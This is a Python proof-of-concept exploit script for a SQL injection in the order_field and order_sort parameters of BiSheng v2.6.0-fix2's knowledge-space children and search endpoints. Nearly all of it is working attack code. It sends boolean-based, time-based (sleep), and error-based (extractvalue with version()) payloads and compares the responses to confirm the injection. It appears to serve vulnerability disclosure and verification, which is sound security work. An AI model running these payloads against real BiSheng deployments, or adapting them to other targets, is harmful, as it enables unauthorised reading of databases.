#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 knowledge-space order_field SQL injection (CWE-89, CVSS 7.7)
# Dynamically verified 2026-11-22 against BiSheng v2.6.0-fix2.

import json
import os
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
COOKIE = os.environ.get("BISHENG_COOKIE", "").strip()
SPACE_ID = os.environ.get("BISHENG_SPACE_ID", "").strip()
TAG = os.environ.get("BISHENG_TAG", "poc")
MARKER = "BISHENG_MARKER_" + TAG

if not COOKIE or not SPACE_ID:
    print("Set BISHENG_COOKIE to your own authenticated session cookie")
    print("and BISHENG_SPACE_ID to a space you can read (exactly two children).")
    sys.exit(2)

CHILDREN = "/api/v1/knowledge/space/" + urllib.parse.quote(SPACE_ID, safe="") + "/children"
SEARCH = "/api/v1/knowledge/space/" + urllib.parse.quote(SPACE_ID, safe="") + "/search"


def get(path, params, timeout=120):
    url = BASE + path + "?" + urllib.parse.urlencode(params, doseq=True)
    req = urllib.request.Request(url)
    req.add_header("Cookie", COOKIE)
    started = time.perf_counter()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            status = resp.status
            raw = resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        status = exc.code
        raw = exc.read().decode("utf-8", "replace")
    except urllib.error.URLError as exc:
        status = -1
        raw = repr(exc)
    elapsed = time.perf_counter() - started
    try:
        body = json.loads(raw)
    except ValueError:
        body = {}
    return status, body, elapsed, raw


def names(body):
    data = body.get("data") if isinstance(body, dict) else None
    if isinstance(data, dict):
        items = data.get("data") or []
    elif isinstance(data, list):
        items = data
    else:
        items = []
    return [item.get("file_name") for item in items if isinstance(item, dict)]


def report(label, status, body, elapsed):
    code = body.get("status_code") if isinstance(body, dict) else None
    print("[*] %s: HTTP %s body_status %s %.3fs" % (label, status, code, elapsed))


base = {"order_sort": "asc", "page_size": "2"}

status, body, elapsed, raw = get(CHILDREN, dict(base, order_field="id"))
report("N0 baseline id", status, body, elapsed)
id_order = names(body)
print("    " + repr(id_order))

status, body, elapsed, raw = get(CHILDREN, dict(base, order_field="if(1=1,id,file_name)"))
report("B1 boolean true", status, body, elapsed)
true_order = names(body)
print("    " + repr(true_order))

status, body, elapsed, raw = get(CHILDREN, dict(base, order_field="if(1=2,id,file_name)"))
report("B2 boolean false", status, body, elapsed)
false_order = names(body)
print("    " + repr(false_order))
print("    boolean payload changed the ORDER BY: %s" % (true_order != false_order))
print("    true equals id order: %s; false equals filename order: %s"
      % (true_order == id_order, false_order == sorted(id_order)))

status, body, elapsed, raw = get(CHILDREN, dict(base, order_field="if(1=1,sleep(1),id)"))
report("T1 time-based true", status, body, elapsed)

status, body, elapsed, raw = get(CHILDREN, dict(base, order_field="if(1=2,sleep(1),id)"))
report("T2 time-based false control", status, body, elapsed)

status, body, elapsed, raw = get(
    CHILDREN, {"order_field": "id", "order_sort": "asc,(select sleep(1))", "page_size": "2"}
)
report("S1 order_sort injection", status, body, elapsed)

status, body, elapsed, raw = get(
    CHILDREN, dict(base, order_field="extractvalue(1,concat(0x7e,(select version())))")
)
report("E1 error-based", status, body, elapsed)
print("    DB error text present: %s" % ("XPATH syntax error" in raw))
print("    error snippet: " + raw[:300].replace("\n", " "))

status, body, elapsed, raw = get(
    SEARCH, {"order_field": "if(1=1,id,file_name)", "order_sort": "asc", "page": "1", "page_size": "20"}
)
report("X1 search boolean true", status, body, elapsed)
search_true = names(body)

status, body, elapsed, raw = get(
    SEARCH, {"order_field": "if(1=2,id,file_name)", "order_sort": "asc", "page": "1", "page_size": "20"}
)
report("X2 search boolean false", status, body, elapsed)
search_false = names(body)
print("    second endpoint (/search) order differs: %s" % (search_true != search_false))

print("[*] marker: " + MARKER)
print("[*] read-only run complete; delete any test folders or space you created.")
